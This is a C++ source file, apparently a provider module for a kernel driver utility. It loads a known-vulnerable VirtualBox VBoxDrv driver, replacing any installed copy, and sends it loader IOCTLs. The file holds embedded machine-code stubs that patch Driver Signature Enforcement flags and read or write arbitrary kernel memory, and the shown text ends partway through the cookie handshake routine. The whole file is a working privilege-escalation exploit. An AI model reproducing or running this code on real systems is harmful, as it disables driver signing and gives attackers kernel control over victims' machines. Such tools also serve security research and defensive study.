/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2026
*
*  TITLE:       VBOX.CPP
*
*  VERSION:     1.51
*
*  DATE:        20 Dec 2026
*
*  Oracle VirtualBox VBoxDrv (pre-3.2 SUPR0 loader interface) provider.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"
#include "idrv/vbox.h"

//
// VirtualBox driver service/device names.
//
#define VBOXDRV_DEVICE_SERVICE  L"VBoxDrv"
#define VBOXUSBMON_SERVICE      L"VBoxUSBMon"
#define VBOXNETADP_SERVICE      L"VBoxNetAdp"
#define VBOXNETLWF_SERVICE      L"VBoxNetLwf"
#define VBOX_REGKEY             L"Software\\Oracle\\VirtualBox"
#define VBOXDRV_IMAGE_NAME      "hamakaze"

//
// Drivers directory relative to system root.
//
#define VBOXDRV_SYSTEM_PATH     L"%SystemRoot%\\system32\\drivers\\VBoxDrv.sys"
#define VBOXDRV_BACKUP_NAME     L"VBoxDrv.backup"

//
// Fake VMMR0 module handle used by LDR_LOAD/CALL_VMMR0.
// Page aligned, forwarded as first argument of the entry point, ignored.
// Value taken from TDL 2.0.0 (supImageHandle).
//
#define VBOXDRV_FAKE_VMMR0      (RTR0PTR)0x1a000

//
// Service ownership tracking.
//
// g_VBoxDrvOwnedService   TRUE if we created the VBoxDrv service ourselves
//                         (no VirtualBox software installed), image lives
//                         in the working directory.
//
// g_VBoxDrvRemoveServiceKey TRUE if during system wide load the VBoxDrv
//                         service key was missing and was created by us,
//                         so it must be removed on stop.
//
static BOOL g_VBoxDrvOwnedService = FALSE;
static BOOL g_VBoxDrvRemoveServiceKey = FALSE;

/*
* VBoxDrv SUPR0 interface definitions.
*
* Ripped from the VirtualBox SUPDrv interface, same as TDL 2.0.0 vbox.h.
* Almost all definitions below belong to innotek/Sun/Oracle.
*
*/

typedef PVOID RTR0PTR;

typedef struct _SUPREQHDR {
    ULONG   u32Cookie;
    ULONG   u32SessionCookie;
    ULONG   cbIn;
    ULONG   cbOut;
    ULONG   fFlags;
    LONG    rc;
} SUPREQHDR, * PSUPREQHDR;

typedef struct _SUPCOOKIE {
    SUPREQHDR Hdr;
    union {
        struct {
            CHAR    szMagic[16];
            ULONG   u32ReqVersion;
            ULONG   u32MinVersion;
        } In;
        struct {
            ULONG   u32Cookie;
            ULONG   u32SessionCookie;
            ULONG   u32SessionVersion;
            ULONG   u32DriverVersion;
            ULONG   cFunctions;
            PVOID   pSession;
        } Out;
    } u;
} SUPCOOKIE, * PSUPCOOKIE;

typedef struct _SUPLDROPEN {
    SUPREQHDR Hdr;
    union {
        struct {
            ULONG   cbImage;
            CHAR    szName[32];
        } In;
        struct {
            RTR0PTR pvImageBase;
            BOOLEAN fNeedsLoading;
        } Out;
    } u;
} SUPLDROPEN, * PSUPLDROPEN;

typedef enum _SUPLDRLOADEP {
    SUPLDRLOADEP_NOTHING = 0,
    SUPLDRLOADEP_VMMR0,
    SUPLDRLOADEP_SERVICE,
    SUPLDRLOADEP_32BIT_HACK = 0x7fffffff
} SUPLDRLOADEP;

typedef struct _SUPLDRLOAD {
    SUPREQHDR Hdr;
    union {
        struct {
            PVOID           pfnModuleInit;
            PVOID           pfnModuleTerm;
            union {
                struct {
                    RTR0PTR pvVMMR0;
                    RTR0PTR pvVMMR0EntryInt;
                    RTR0PTR pvVMMR0EntryFast;
                    RTR0PTR pvVMMR0EntryEx;
                } VMMR0;
                struct {
                    RTR0PTR pfnServiceReq;
                    RTR0PTR apvReserved[3];
                } Service;
            } EP;
            RTR0PTR         pvImageBase;
            SUPLDRLOADEP    eEPType;
            ULONG           offSymbols;
            ULONG           cSymbols;
            ULONG           offStrTab;
            ULONG           cbStrTab;
            ULONG           cbImage;
            CHAR            achImage[1];
        } In;
    } u;
} SUPLDRLOAD, * PSUPLDRLOAD;

typedef struct _SUPLDRFREE {
    SUPREQHDR Hdr;
    union {
        struct {
            RTR0PTR pvImageBase;
        } In;
    } u;
} SUPLDRFREE, * PSUPLDRFREE;

typedef struct _SUPCALLVMMR0 {
    SUPREQHDR Hdr;
    union {
        struct {
            ULONG64 pVMR0;
            ULONG   idCpu;
            ULONG   uOperation;
            ULONG64 u64Arg;
        } In30;
        struct {
            ULONG64 pVMR0;
            ULONG   uOperation;
            ULONG   u32Reserved;
            ULONG64 u64Arg;
        } In20;
    } u;
} SUPCALLVMMR0, * PSUPCALLVMMR0;

#define RT_SIZEOFMEMB(type, member) (sizeof(((type *)(void *)0)->member))
#define RT_UOFFSETOF(type, field)   ((ULONG)(ULONG_PTR)&(((type *)0)->field))

#define SUPCOOKIE_INITIAL_COOKIE    0x69726f74  /* 'tori' */
#define SUPCOOKIE_MAGIC             "The Magic Word!"

#define SUPREQHDR_FLAGS_MAGIC       0x42000042
#define SUPREQHDR_FLAGS_DEFAULT     SUPREQHDR_FLAGS_MAGIC

#define VINF_SUCCESS                0
#define VERR_VERSION_MISMATCH       (-11)

#define SUP_IOCTL_FLAG              128

#define SUP_CTL_CODE_SIZE(Function, Size) \
    CTL_CODE(FILE_DEVICE_UNKNOWN, (Function) | SUP_IOCTL_FLAG, METHOD_BUFFERED, FILE_WRITE_ACCESS)
#define SUP_CTL_CODE_BIG(Function) \
    CTL_CODE(FILE_DEVICE_UNKNOWN, (Function) | SUP_IOCTL_FLAG, METHOD_BUFFERED, FILE_WRITE_ACCESS)

#define SUP_IOCTL_COOKIE                SUP_CTL_CODE_SIZE(1, 0)
#define SUP_IOCTL_LDR_OPEN              SUP_CTL_CODE_SIZE(5, 0)  /* 1.6.x/2.x */
#define SUP_IOCTL_LDR_LOAD              SUP_CTL_CODE_BIG(6)      /* 1.6.x/2.x */
#define SUP_IOCTL_LDR_FREE              SUP_CTL_CODE_SIZE(7, 0)  /* 1.6.x/2.x */
#define SUP_IOCTL_LDR_OPEN_30           SUP_CTL_CODE_SIZE(3, 0)  /* 3.0.x/3.1.x */
#define SUP_IOCTL_LDR_LOAD_30           SUP_CTL_CODE_BIG(4)      /* 3.0.x/3.1.x */
#define SUP_IOCTL_LDR_FREE_30           SUP_CTL_CODE_SIZE(5, 0)  /* 3.0.x/3.1.x */
#define SUP_IOCTL_CALL_VMMR0_20         SUP_CTL_CODE_SIZE(9, 0)  /* 1.6.x/2.x */
#define SUP_IOCTL_CALL_VMMR0_30         SUP_CTL_CODE_SIZE(7, 0)  /* 3.0.x/3.1.x */

#define SUP_IOCTL_COOKIE_SIZE_IN        (sizeof(SUPREQHDR) + RT_SIZEOFMEMB(SUPCOOKIE, u.In))
#define SUP_IOCTL_COOKIE_SIZE_OUT       (sizeof(SUPREQHDR) + RT_SIZEOFMEMB(SUPCOOKIE, u.Out))
#define SUP_IOCTL_LDR_OPEN_SIZE_IN      (sizeof(SUPLDROPEN))
#define SUP_IOCTL_LDR_OPEN_SIZE_OUT     (sizeof(SUPREQHDR) + RT_SIZEOFMEMB(SUPLDROPEN, u.Out))
#define SUP_IOCTL_LDR_LOAD_SIZE_IN(cbImage) (RT_UOFFSETOF(SUPLDRLOAD, u.In.achImage) + (cbImage))
#define SUP_IOCTL_LDR_LOAD_SIZE_OUT     (sizeof(SUPREQHDR))
#define SUP_IOCTL_LDR_FREE_SIZE_IN      (sizeof(SUPLDRFREE))
#define SUP_IOCTL_LDR_FREE_SIZE_OUT     (sizeof(SUPREQHDR))
#define SUP_IOCTL_CALL_VMMR0_SIZE_IN    (sizeof(SUPCALLVMMR0))
#define SUP_IOCTL_CALL_VMMR0_SIZE_OUT   (sizeof(SUPCALLVMMR0))

//
// SUPDRV_IOC handshake values (see TDL 2.0.0 vbox.h).
//
#define SUPDRV_IOC_VERSION_3_2          0x00140000  /* B-form LDR_OPEN, unsupported */
#define SUPDRV_IOC_VERSION_3_0          0x000e0000  /* 3.0.x/3.1.x wire forms */
#define SUPDRV_IOC_VERSION_1_6          0x00070002  /* 1.6.x wire forms */

//
// Wire forms used by the current session, set after the cookie handshake.
//
static ULONG g_VBoxCtlLdrOpen = SUP_IOCTL_LDR_OPEN;
static ULONG g_VBoxCtlLdrLoad = SUP_IOCTL_LDR_LOAD;
static ULONG g_VBoxCtlLdrFree = SUP_IOCTL_LDR_FREE;
static ULONG g_VBoxCtlCallVMMR0 = SUP_IOCTL_CALL_VMMR0_20;
static BOOL  g_VBoxWireForm30 = FALSE;

/*
* VBoxDrv entry point bootstrap stubs.
*
* The driver calls the uploaded image at pvVMMR0EntryEx (= pvImageBase) with
* the following arguments (see TDL 2.0.0, main.c):
*
*   1.6.x/2.x : EntryEx(pVM, uOp, NULL, u64Arg[, pSession])
*               u64Arg is the 4th argument, passed in R9
*   3.0/3.1.x : EntryEx(pVM, idCpu, uOp, NULL, u64Arg, pSession)
*               u64Arg is the 5th argument, passed on the stack at [rsp+28h]
*
* Every image uploaded by this provider shares the same layout: the bootstrap
* stub occupies the first bytes (offset 0x0..0x7) and the actual code begins
* at VBOX_INITCODE_OFFSET (0x10), see the SHELLCODE structure where the
* loader routine follows the Size/Hash/Callback header fields. KDU shellcode
* V4 (ScLoaderRoutineV1) expects its only argument (the SHELLCODE structure
* pointer) in RCX, raw code ignores it. Upload address is selected by the
* CALL_VMMR0 u64Arg field, so the stub below moves it into RCX and jumps to
* the code at offset 0x10.
*
*   mov rcx, [rsp+28h]      ; 48 8B 4C 24 28   (3.0.x/3.1.x form)
*   mov rcx, r9             ; 4C 89 C9         (1.6.x/2.x form)
*   jmp +N                  ; EB xx            target = offset 0x10
*
*/

#define VBOX_INITCODE_OFFSET        0x10

static const BYTE g_VBoxInitCode30[] = {
    0x48, 0x8B, 0x4C, 0x24, 0x28,   // mov rcx, [rsp+28h] ; u64Arg (arg 5)
    0xEB, 0x09                      // jmp +9             ; -> offset 0x10
};

static const BYTE g_VBoxInitCodeLegacy[] = {
    0x4C, 0x89, 0xC9,               // mov rcx, r9        ; u64Arg (arg 4)
    0xEB, 0x0B                      // jmp +11            ; -> offset 0x10
};

/*
* DSE flags patch stub.
*
* Analog of the shared BaseShellDSEFix (shellmasm.asm) with two provider
* specific differences:
*
*   1. Writes a DWORD (4 bytes) instead of a QWORD. This matches the write
*      width of the KDUControlDSE helper used by read/write class providers
*      and avoids zeroing the adjacent 4 bytes of ci.dll data.
*   2. Returns VINF_SUCCESS (xor eax, eax) so the SUP_IOCTL_CALL_VMMR0
*      result deterministically reports success: VBoxDrv!supdrvIOCtl stores
*      the entry point return value in Hdr.rc.
*
*   mov rax, <Address>          48 B8 imm64     patch at +0x02
*   mov edx, <DSEValue>         BA imm32        patch at +0x0B
*   mov dword ptr [rax], edx    89 10
*   xor eax, eax                31 C0
*   ret                         C3
*
*/

static const BYTE g_VBoxDSEFixStub[] = {
    0x48, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov rax, <Address>
    0xBA, 0x00, 0x00, 0x00, 0x00,                               // mov edx, <DSEValue>
    0x89, 0x10,                                                 // mov dword ptr [rax], edx
    0x31, 0xC0,                                                 // xor eax, eax
    0xC3                                                        // ret
};

#define VBOX_DSEFIX_ADDR_OFFSET     0x02
#define VBOX_DSEFIX_VALUE_OFFSET    0x0B

/*
* Kernel virtual memory read/write stubs.
*
* The SUPR0 loader primitive has no read/write requests, both directions are
* implemented as a rep movsb stub executed through the same LDR_OPEN /
* LDR_LOAD / CALL_VMMR0 / LDR_FREE cycle used by the mapper.
*
* Read stub copies kernel memory into a user buffer of the calling process
* (the CALL_VMMR0 request runs synchronously on the caller thread, so the
* caller process address space is current and the user pointer is valid).
* On SMAP capable CPUs direct user page access from kernel faults with #AC,
* the SMAP template wraps the copy with stac/clac; CPU support is queried
* at runtime (VBoxpIsSmapSupported) and the plain template is used on
* pre-SMAP CPUs where stac would #UD. User buffer pages are locked for the
* duration of the call (VBoxpReadKernelVM).
*
*   push rdi                57
*   push rsi                56
*   mov rsi, <Source>       48 BE imm64     patch at +0x04
*   mov rdi, <Destination>  48 BF imm64     patch at +0x0E
*   mov rcx, <Size>         48 B9 imm64     patch at +0x18
*   cld                     FC
*   stac                    0F 01 CB        SMAP template only
*   rep movsb               F3 A4
*   clac                    0F 01 CA        SMAP template only
*   pop rsi                 5E
*   pop rdi                 5F
*   xor eax, eax            31 C0
*   ret                     C3
*
*/
static const BYTE g_VBoxReadStubSmap[] = {
    0x57, 0x56,
    0x48, 0xBE, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xBF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xFC,
    0x0F, 0x01, 0xCB,
    0xF3, 0xA4,
    0x0F, 0x01, 0xCA,
    0x5E, 0x5F,
    0x31, 0xC0,
    0xC3
};

static const BYTE g_VBoxReadStubPlain[] = {
    0x57, 0x56,
    0x48, 0xBE, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xBF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xFC,
    0xF3, 0xA4,
    0x5E, 0x5F,
    0x31, 0xC0,
    0xC3
};

#define VBOX_READ_SRC_OFFSET        0x04
#define VBOX_READ_DST_OFFSET        0x0E
#define VBOX_READ_SIZE_OFFSET       0x18

/*
* Write stub copies NumberOfBytes from an embedded data blob (part of the
* uploaded image, referenced rip relative) into kernel memory. No user mode
* memory is accessed, SMAP does not apply.
*
*   push rdi                57
*   push rsi                56
*   mov rdi, <Destination>  48 BF imm64     patch at +0x04
*   lea rsi, [rip+disp32]   48 8D 35 d32    disp patched at +0x0F
*   mov rcx, <Size>         48 B9 imm64     patch at +0x15
*   cld                     FC
*   rep movsb               F3 A4
*   pop rsi                 5E
*   pop rdi                 5F
*   xor eax, eax            31 C0
*   ret                     C3
*   <data blob>
*
*/
static const BYTE g_VBoxWriteStub[] = {
    0x57, 0x56,
    0x48, 0xBF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x8D, 0x35, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xFC,
    0xF3, 0xA4,
    0x5E, 0x5F,
    0x31, 0xC0,
    0xC3
};

#define VBOX_WRITE_DEST_OFFSET      0x04
#define VBOX_WRITE_DISP_OFFSET      0x0F
#define VBOX_WRITE_SIZE_OFFSET      0x15
#define VBOX_WRITE_CODE_SIZE        0x25    /* stub length, data blob follows */
#define VBOX_WRITE_DATA_OFFSET      0x25    /* rip delta: data offset minus lea end (0x13) */

//
// Sanity limit for a single read/write operation (image upload size).
//
#define VBOX_RW_MAX_BYTES           0x10000

//
// SUPR0 loader slot names must be unique while open, so every upload cycle
// uses its own name (slot is released by SUP_IOCTL_LDR_FREE before the next
// cycle, but a unique suffix keeps failures from poisoning the next run).
//
static volatile LONG g_VBoxImageIndex = 0;

/*
* VBoxpBuildImageName
*
* Purpose:
*
* Build unique SUPR0 loader image name (base name + per-run counter).
*
*/
VOID VBoxpBuildImageName(
    _Out_writes_(BufferCch) PCHAR Buffer,
    _In_ ULONG BufferCch
)
{
    ULONG imageIndex = (ULONG)InterlockedIncrement(&g_VBoxImageIndex);

    RtlSecureZeroMemory(Buffer, BufferCch);
    StringCchPrintfA(Buffer, BufferCch, "%s%lu", VBOXDRV_IMAGE_NAME, imageIndex);
}

/*
* VBoxpIsSmapSupported
*
* Purpose:
*
* Return TRUE if CPU supports Supervisor Mode Access Prevention (SMAP),
* CPUID leaf 7, EBX bit 20. Result is cached on first call.
*
*/
BOOL VBoxpIsSmapSupported(
    VOID
)
{
    static BOOL bInitialized = FALSE;
    static BOOL bSmapSupported = FALSE;
    INT cpuInfo[4];

    if (!bInitialized) {

        RtlSecureZeroMemory(cpuInfo, sizeof(cpuInfo));
        __cpuid(cpuInfo, 0);

        if (cpuInfo[0] >= 7) {
            __cpuidex(cpuInfo, 7, 0);
            bSmapSupported = ((cpuInfo[1] & (1 << 20)) != 0);
        }

        bInitialized = TRUE;
    }

    return bSmapSupported;
}

/*
* VBoxIsVirtualBoxInstalled
*
* Purpose:
*
* Check VirtualBox software installation state (registry key presence).
*
*/
BOOL VBoxIsVirtualBoxInstalled(
    VOID
)
{
    BOOL bPresent = FALSE;
    HKEY hKey = NULL;

    RegOpenKeyEx(HKEY_LOCAL_MACHINE,
        VBOX_REGKEY,
        0,
        KEY_READ,
        &hKey);

    bPresent = (hKey != NULL);

    if (hKey)
        RegCloseKey(hKey);

    return bPresent;
}

/*
* VBoxFileExists
*
* Purpose:
*
* Return TRUE if file exists.
*
*/
BOOL VBoxFileExists(
    _In_ LPCWSTR FileName
)
{
    DWORD dwAttributes = GetFileAttributes(FileName);
    return ((dwAttributes != INVALID_FILE_ATTRIBUTES) &&
        !(dwAttributes & FILE_ATTRIBUTE_DIRECTORY));
}

/*
* VBoxServiceKeyExists
*
* Purpose:
*
* Return TRUE if given service registry key exists.
*
*/
BOOL VBoxServiceKeyExists(
    _In_ LPCWSTR ServiceName
)
{
    BOOL bResult = FALSE;
    HKEY hKey = NULL;
    WCHAR szKeyName[MAX_PATH + 1];

    RtlSecureZeroMemory(szKeyName, sizeof(szKeyName));
    StringCchPrintf(szKeyName, RTL_NUMBER_OF(szKeyName),
        L"SYSTEM\\CurrentControlSet\\Services\\%ws",
        ServiceName);

    if (ERROR_SUCCESS == RegOpenKeyEx(HKEY_LOCAL_MACHINE,
        szKeyName,
        0,
        KEY_READ,
        &hKey))
    {
        RegCloseKey(hKey);
        bResult = TRUE;
    }

    return bResult;
}

/*
* VBoxStopService
*
* Purpose:
*
* Stop (unload) given service kernel driver.
* Service key is not created and not removed.
*
*/
BOOL VBoxStopService(
    _In_ LPCWSTR ServiceName
)
{
    BOOL bResult = FALSE;
    NTSTATUS ntStatus;
    UNICODE_STRING usKey;
    WCHAR szKeyName[MAX_PATH + 1];

    if (!VBoxServiceKeyExists(ServiceName)) {

        supPrintfEvent(kduEventInformation,
            "[+] Service \"%ws\" is not present, skip\r\n", ServiceName);

        return TRUE;
    }

    RtlSecureZeroMemory(szKeyName, sizeof(szKeyName));
    StringCchPrintf(szKeyName, RTL_NUMBER_OF(szKeyName),
        L"%ws\\SYSTEM\\CurrentControlSet\\Services\\%ws",
        NT_REG_PREP,
        ServiceName);

    RtlInitUnicodeString(&usKey, szKeyName);

    ntStatus = NtUnloadDriver(&usKey);
    if (NT_SUCCESS(ntStatus)) {

        supPrintfEvent(kduEventInformation,
            "[+] Service \"%ws\" stopped\r\n", ServiceName);

        bResult = TRUE;
    }
    else {
        supPrintfEvent(kduEventError,
            "[!] Service \"%ws\" stop failed, NTSTATUS (0x%lX)\r\n",
            ServiceName, ntStatus);
    }

    return bResult;
}

/*
* VBoxStopVBoxServices
*
* Purpose:
*
* Stop all VirtualBox companion drivers and then the main VBoxDrv service.
* Unload order is sensitive, same as in TDL 2.0.0.
*
*/
BOOL VBoxStopVBoxServices(
    VOID
)
{
    //
    // Lookup main vbox driver device, if found, try to unload all possible,
    // unload order is sensitive.
    //
    if (!supIsObjectExists((LPWSTR)L"\\Device", (LPWSTR)VBOXDRV_DEVICE_SERVICE))
        return TRUE;

    supPrintfEvent(kduEventInformation,
        "[+] Active VirtualBox found in system, attempt stop (unload) it drivers\r\n");

    if (!VBoxStopService(VBOXUSBMON_SERVICE))
        return FALSE;

    if (!VBoxStopService(VBOXNETADP_SERVICE))
        return FALSE;

    if (!VBoxStopService(VBOXNETLWF_SERVICE))
        return FALSE;

    Sleep(1000);

    if (!VBoxStopService(VBOXDRV_DEVICE_SERVICE))
        return FALSE;

    return TRUE;
}

/*
* VBoxBackupDriverFile
*
* Purpose:
*
* Backup or restore system wide VBoxDrv.sys image.
*
*/
BOOL VBoxBackupDriverFile(
    _In_ BOOL bRestore
)
{
    BOOL bResult = FALSE;
    WCHAR szDriverDirName[MAX_PATH * 2];
    WCHAR szOldDriverName[MAX_PATH * 2];
    WCHAR szNewDriverName[MAX_PATH * 2];

    RtlSecureZeroMemory(szDriverDirName, sizeof(szDriverDirName));
    if (!GetSystemDirectory(szDriverDirName, MAX_PATH))
        return FALSE;

    _strcat(szDriverDirName, TEXT("\\drivers\\"));

    RtlSecureZeroMemory(szOldDriverName, sizeof(szOldDriverName));
    RtlSecureZeroMemory(szNewDriverName, sizeof(szNewDriverName));

    if (bRestore) {
        _strcpy(szOldDriverName, szDriverDirName);
        _strcat(szOldDriverName, VBOXDRV_BACKUP_NAME);
        if (VBoxFileExists(szOldDriverName)) {
            _strcpy(szNewDriverName, szDriverDirName);
            _strcat(szNewDriverName, VBOXDRV_DEVICE_SERVICE);
            _strcat(szNewDriverName, TEXT(".sys"));
            bResult = MoveFileEx(szOldDriverName, szNewDriverName,
                MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
        }
        else {
            //
            // Nothing to restore.
            //
            bResult = TRUE;
        }
    }
    else {
        _strcpy(szOldDriverName, szDriverDirName);
        _strcat(szOldDriverName, VBOXDRV_DEVICE_SERVICE);
        _strcat(szOldDriverName, TEXT(".sys"));
        if (VBoxFileExists(szOldDriverName)) {
            _strcpy(szNewDriverName, szDriverDirName);
            _strcat(szNewDriverName, VBOXDRV_BACKUP_NAME);
            bResult = MoveFileEx(szOldDriverName, szNewDriverName,
                MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
        }
        else {
            //
            // Nothing to backup.
            //
            bResult = TRUE;
        }
    }

    if (!bResult)
        supShowWin32Error("[!] VBoxDrv image backup/restore failed", GetLastError());

    return bResult;
}

/*
* VBoxGetSystemDriverPath
*
* Purpose:
*
* Expand and return full path to the system wide VBoxDrv image.
*
*/
BOOL VBoxGetSystemDriverPath(
    _Out_writes_(NumberOfChars) LPWSTR Buffer,
    _In_ ULONG NumberOfChars
)
{
    if (0 == supExpandEnvironmentStrings(VBOXDRV_SYSTEM_PATH,
        Buffer,
        NumberOfChars))
    {
        supShowWin32Error("[!] VBoxDrv path expansion failed", GetLastError());
        return FALSE;
    }
    return TRUE;
}

/*
* VBoxLoadSystemWideDriver
*
* Purpose:
*
* Load VBoxDrv image dropped to the system drivers directory.
* If VirtualBox service key is present, load driver through it without
* modifying registry values, otherwise create our own service entry.
*
*/
BOOL VBoxLoadSystemWideDriver(
    VOID
)
{
    BOOL bResult = FALSE;
    NTSTATUS ntStatus;
    UNICODE_STRING usKey;
    WCHAR szKeyName[MAX_PATH + 1];
    WCHAR szImagePath[MAX_PATH * 2];

    RtlSecureZeroMemory(szImagePath, sizeof(szImagePath));
    if (!VBoxGetSystemDriverPath(szImagePath, RTL_NUMBER_OF(szImagePath)))
        return FALSE;

    if (VBoxServiceKeyExists(VBOXDRV_DEVICE_SERVICE)) {

        //
        // Load through existing service key, do not touch registry values.
        //
        RtlSecureZeroMemory(szKeyName, sizeof(szKeyName));
        StringCchPrintf(szKeyName, RTL_NUMBER_OF(szKeyName),
            L"%ws\\SYSTEM\\CurrentControlSet\\Services\\%ws",
            NT_REG_PREP,
            VBOXDRV_DEVICE_SERVICE);

        RtlInitUnicodeString(&usKey, szKeyName);
        ntStatus = NtLoadDriver(&usKey);

        bResult = NT_SUCCESS(ntStatus);
        if (!bResult) {
            supPrintfEvent(kduEventError,
                "[!] VBoxDrv service load failed, NTSTATUS (0x%lX)\r\n", ntStatus);
        }

    }
    else {

        //
        // No service entry, create one pointing to the system wide image.
        //
        g_VBoxDrvRemoveServiceKey = TRUE;

        ntStatus = supLoadDriverEx(VBOXDRV_DEVICE_SERVICE,
            szImagePath,
            FALSE,
            NULL,
            NULL);

        bResult = NT_SUCCESS(ntStatus);
        if (!bResult) {
            supShowHardError("[!] Unable to load VBoxDrv service", ntStatus);
        }
    }

    return bResult;
}

/*
* VBoxStartVulnerableDriver
*
* Purpose:
*
* Load/open vulnerable driver callback.
*
* Special handling required by this provider:
*   - If VirtualBox is installed, companion services (VBoxUSBMon, VBoxNetAdp,
*     VBoxNetLwf, VBoxDrv) are stopped in sensitive order and the original
*     VBoxDrv.sys image is backed up before our image is dropped.
*   - If VirtualBox is not installed, our image is dropped to the working
*     directory and a new VBoxDrv service is created for it.
*   - Original image is restored during VBoxStopVulnerableDriver.
*
*/
BOOL VBoxStartVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    BOOL bLoaded = FALSE;
    BOOL bVBoxInstalled;
    ULONG resourceSize = 0;
    ULONG writeBytes;
    NTSTATUS ntStatus;
    PBYTE drvBuffer = NULL;
    LPWSTR lpFullFileName = Context->DriverFileName;
    KDU_DB_ENTRY* provLoadData = Context->Provider->LoadData;

    bVBoxInstalled = VBoxIsVirtualBoxInstalled();
    g_VBoxDrvOwnedService = !bVBoxInstalled;
    g_VBoxDrvRemoveServiceKey = FALSE;

    if (bVBoxInstalled) {
        supPrintfEvent(kduEventInformation,
            "[+] Detected VirtualBox software installation, driver backup will be done\r\n");
    }

    do {

        if (!VBoxStopVBoxServices())
            break;

        //
        // If VBox software present, backup it driver, do it before dropping ours.
        // Ignore error if file not found.
        //
        if (bVBoxInstalled) {
            if (!VBoxBackupDriverFile(FALSE)) {
                supPrintfEvent(kduEventError,
                    "[!] Error while doing VirtualBox driver backup\r\n");
            }
            else {
                supPrintfEvent(kduEventInformation,
                    "[+] VirtualBox driver backup done\r\n");
            }
        }

        //
        // Extract vulnerable driver image from the providers database.
        //
        drvBuffer = (PBYTE)KDULoadResource(provLoadData->ResourceId,
            Context->ModuleBase,
            &resourceSize,
            PROVIDER_RES_KEY,
            provLoadData->IgnoreChecksum ? FALSE : TRUE);

        if (drvBuffer == NULL) {
            supPrintfEvent(kduEventError,
                "[!] Driver resource id cannot be found %lu\r\n",
                provLoadData->ResourceId);
            break;
        }

        if (bVBoxInstalled) {

            WCHAR szImagePath[MAX_PATH * 2];

            RtlSecureZeroMemory(szImagePath, sizeof(szImagePath));
            if (!VBoxGetSystemDriverPath(szImagePath, RTL_NUMBER_OF(szImagePath)))
                break;

            printf_s("[+] Extracting vulnerable driver as \"%ws\"\r\n", szImagePath);

            writeBytes = (ULONG)supWriteBufferToFile(szImagePath,
                drvBuffer,
                resourceSize,
                TRUE,
                FALSE,
                NULL);

            if (writeBytes != resourceSize) {
                supPrintfEvent(kduEventError,
                    "[!] Error writing VirtualBox driver on disk\r\n");
                break;
            }

            bLoaded = VBoxLoadSystemWideDriver();

        }
        else {

            printf_s("[+] Extracting vulnerable driver as \"%ws\"\r\n", lpFullFileName);

            writeBytes = (ULONG)supWriteBufferToFile(lpFullFileName,
                drvBuffer,
                resourceSize,
                TRUE,
                FALSE,
                NULL);

            if (writeBytes != resourceSize) {
                supPrintfEvent(kduEventError,
                    "[!] Error writing VirtualBox driver on disk\r\n");
                break;
            }

            ntStatus = supLoadDriver(VBOXDRV_DEVICE_SERVICE,
                lpFullFileName,
                FALSE);

            if (NT_SUCCESS(ntStatus)) {
                supPrintfEvent(kduEventInformation,
                    "[+] Vulnerable driver \"%ws\" loaded\r\n", VBOXDRV_DEVICE_SERVICE);
                bLoaded = TRUE;
            }
            else {
                supShowHardError("[!] Unable to load vulnerable driver", ntStatus);
                DeleteFile(lpFullFileName);
                break;
            }

        }

    } while (FALSE);

    if (drvBuffer)
        supHeapFree(drvBuffer);

    if (bLoaded) {
        KDUProvOpenVulnerableDriverAndRunCallbacks(Context);
    }

    return (Context->DeviceHandle != NULL);
}

/*
* VBoxStopVulnerableDriver
*
* Purpose:
*
* Unload previously loaded vulnerable driver.
* If VirtualBox software is installed, restore original driver image.
*
*/
void VBoxStopVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    BOOLEAN fRemoveKey;
    LPWSTR lpFullFileName = Context->DriverFileName;
    NTSTATUS ntStatus;

    fRemoveKey = (g_VBoxDrvOwnedService || g_VBoxDrvRemoveServiceKey);

    ntStatus = supUnloadDriver(VBOXDRV_DEVICE_SERVICE, fRemoveKey);
    if (!NT_SUCCESS(ntStatus)) {

        supShowHardError("[!] Unable to unload vulnerable driver", ntStatus);

    }
    else {

        supPrintfEvent(kduEventInformation,
            "[+] Vulnerable driver \"%ws\" unloaded\r\n", VBOXDRV_DEVICE_SERVICE);

        if (g_VBoxDrvOwnedService) {

            if (supDeleteFileWithWait(1000, 5, lpFullFileName))
                printf_s("[+] Vulnerable driver file removed\r\n");

        }
        else {

            if (VBoxBackupDriverFile(TRUE))
                supPrintfEvent(kduEventInformation,
                    "[+] Original VirtualBox driver restored from backup\r\n");
            else
                supPrintfEvent(kduEventError,
                    "[!] Unexpected error while restoring original driver from backup\r\n");

        }

        Context->ProviderState = StateUnloaded;
    }
}

/*
* VBoxIssueCookie
*
* Purpose:
*
* SUP_IOCTL_COOKIE handshake, adaptive mode.
*
*/
BOOL VBoxIssueCookie(
    _In_ HANDLE DeviceHandle,
    _Out_ PSUPCOOKIE Cookie
)
{
    ULONG uIOCVersion;

    RtlSecureZeroMemory(Cookie, sizeof(SUPCOOKIE));
    Cookie->Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE;
    Cookie->Hdr.cbIn = SUP_IOCTL_COOKIE_SIZE_IN;
    Cookie->Hdr.cbOut = SUP_IOCTL_COOKIE_SIZE_OUT;
    Cookie->Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
